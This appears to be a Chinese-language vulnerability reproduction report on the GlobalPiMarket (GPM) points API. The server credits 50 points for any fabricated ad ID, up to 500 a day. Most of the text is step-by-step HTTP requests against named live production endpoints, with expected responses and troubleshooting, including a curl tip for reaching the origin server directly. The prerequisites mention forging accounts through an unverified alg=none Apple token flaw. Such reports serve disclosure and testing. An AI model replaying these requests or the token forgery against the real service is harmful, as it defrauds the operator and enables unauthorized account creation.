# GPM GlobalPiMarket POST /points/add 广告真实性零校验 → 任意账号每日刷满 500 积分

## 结论

`POST https://apimainnet.globalpimarket.com/points/add` 只校验「请求是否携带有效 GPM JWT」，
对请求体 `adId` **不做任何真实性校验**：不向 Pi 广告 SDK 回查、不校验该 adId 是否属于当前用户、
不校验它是否对应一个真实的激励广告观看会话。任意非空字符串都会被记一条 `Rewarded ad` 并 +50 积分。

服务端只做两件限制：

1. **全局 adId 去重**（同一字符串第二次使用返回 400 `Este anuncio ya fue usado`，跨账号也拦）；
2. **每日限额** `dailyEarned / dailyLimit = 500`。

因此任意 GPM 账号每天换 10 个随机字符串即可足额刷满 500 积分，无需真实观看任何广告。
积分可兑换应用内付费功能：No ads 30 天 750 分、Highlight product 750 分、Fast reply badge 1500 分、
Carousel 500 分、Pi NOW activation 100 分。

**定性**：写侧业务逻辑 / 权益绕过（服务端信任客户端声明的事件为真），
**不是**跨用户 IDOR —— 写侧身份严格取自 JWT，附带 `userId` / `user_id` / query / path 均无法为他人加分。
影响范围限于 GPM 应用内积分账本，不触及 Pi 主网余额，故 medium。

## 前置条件

1. 一个 `scope=full_access` 的自建 Pi 账号 Bearer。
   （本目标可用 `POST https://api.minepi.com/api/users/apple` 的 Apple identity token 未验签 alg=none 缺陷零成本自建。）
2. 对该账号自签该应用的 app-scoped 令牌：

```http
POST https://socialchain.app/api/apps/consent_sharing
Authorization: Bearer <自建 full_access Bearer>
Content-Type: application/json

{"app_slug":"pgm-piglobalmarket","scopes":["username","payments","wallet_address"]}
```

预期 200，`oauth.access_token` 非空。

3. 用该 app 令牌换 GPM 自有 JWT：

```http
POST https://apimainnet.globalpimarket.com/users/v2/login
Content-Type: application/json

{"accessToken":"<上一步 access_token>","user":{"uid":"<pi uid>","username":null}}
```

预期 200：`{"status":"ok","token":"<GPM JWT>","userInfo":{"id":<数字 id>,"role":"User",...}}`

> 不要拿 Pi Bearer 直接打 GPM 后端，必然 401；必须先换 GPM JWT。

## 验证步骤（四步，缺一不可）

### A) 记录基线

```http
GET https://apimainnet.globalpimarket.com/points/history/<自己的 user_id>
Authorization: Bearer <GPM JWT>
```

预期 200，账本只有一条：

```json
{"status":"ok","history":[{"user_id":267065,"type":"Earned","amount":50,"description":"Daily login"}],"pagination":{"total":1}}
```

### B) 发一个明显不是真实广告 ID 的 1 字符串（核心判定）

```http
POST https://apimainnet.globalpimarket.com/points/add
Authorization: Bearer <GPM JWT>
Content-Type: application/json

{"adId":"x"}
```

预期 200：

```json
{"status":"ok","message":"Puntos añadidos correctamente","balance":100,
 "pointsAward":{"requestedAmount":50,"awardedAmount":50,"balance":100,"dailyEarned":100,"dailyLimit":500}}
```

`"x"` 不可能是真实广告会话 ID，却记账 +50 → **adId 真实性零校验成立**。
换成 32 位 hex、64 个 `a` 的串同样成功（余额 150 / 200 递增），说明与格式无关，只要是非空字符串。

### C) 随机串重复刷到日上限

每次换一个新的随机 UUID：

```json
{"adId":"<每次换一个随机 UUID>"}
```

每次 200、`awardedAmount=50`。`dailyEarned` 达到 500 后再发一次：

```json
{"status":"ok","balance":500,
 "pointsAward":{"awardedAmount":0,"dailyEarned":500,"dailyLimit":500,"warningCode":"POINTS_DAILY_LIMIT_REACHED"}}
```

拦截只来自日限额，而不是广告真伪校验 —— 这是与「服务端有广告回查」最关键的区别证据。

### D) 双通道回读，确认积分真实入账

```http
GET https://apimainnet.globalpimarket.com/points/history/<自己的 user_id>
Authorization: Bearer <GPM JWT>
```

预期 `history` 共 10 条：9 条 `{"type":"Earned","amount":50,"description":"Rewarded ad"}` + 1 条 `Daily login`。

```http
GET https://apimainnet.globalpimarket.com/users/v2/user/profile
Authorization: Bearer <GPM JWT>
```

预期 `pointsAward` 为 `{"balance":500,"dailyEarned":500,"dailyLimit":500}`。

## 必做的三组对照

| 对照 | 请求 | 预期 |
|---|---|---|
| 参数必填 | `{}` | 400 `"adId" is required` |
| 参数类型 | `{"adId":null}` | 400 `must be a string` |
| 参数空值 | `{"adId":""}` | 400 `is not allowed to be empty` |
| 无身份 | 不带 Authorization | 401 `Authentication required` |
| 去重 | 复用已用过的 adId（可换另一个账号发） | 400 `Este anuncio ya fue usado` —— **全局**去重 |
| 越权写 | A 的 JWT + `{"adId":"...","userId":<B id>}` / `{"adId":"...","user_id":<B id>}` / `?userId=<B id>` | 200 但积分加在 A 身上；B 的 `/points/history/<B id>` 零增量 |

最后一组是防止把本条误报成「可给他人加分」的 IDOR 的必要证据：写侧主体只来自 JWT。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 401 `Authentication required` | 直接用了 Pi Bearer，没换 GPM 自有 JWT |
| 401 `Invalid token` | JWT 过期 / 复制残缺 / 换了域名 |
| 400 `Este anuncio ya fue usado` | adId 已被用过（全局去重），必须每次换新随机串 |
| 200 但 `awardedAmount=0` | 当日已达 `dailyLimit=500`，换账号或次日再测 |
| 400 `"adId" is required` | 漏 adId 字段，或请求缺 `Content-Type: application/json` |
| curl SSL / SNI 异常 | 前置有 SNI 分流，用 `--http1.1 --resolve apimainnet.globalpimarket.com:443:<源站 IP>` 直连 |

## 关联

- 同 API 的读侧缺陷（按 `user_id` 读他人账本）见 `gpm-globalpimarket-points-history-userid-idor`，
  身份链（自建 Pi 账号 → 自签 app 令牌 → GPM JWT）与该条完全一致。
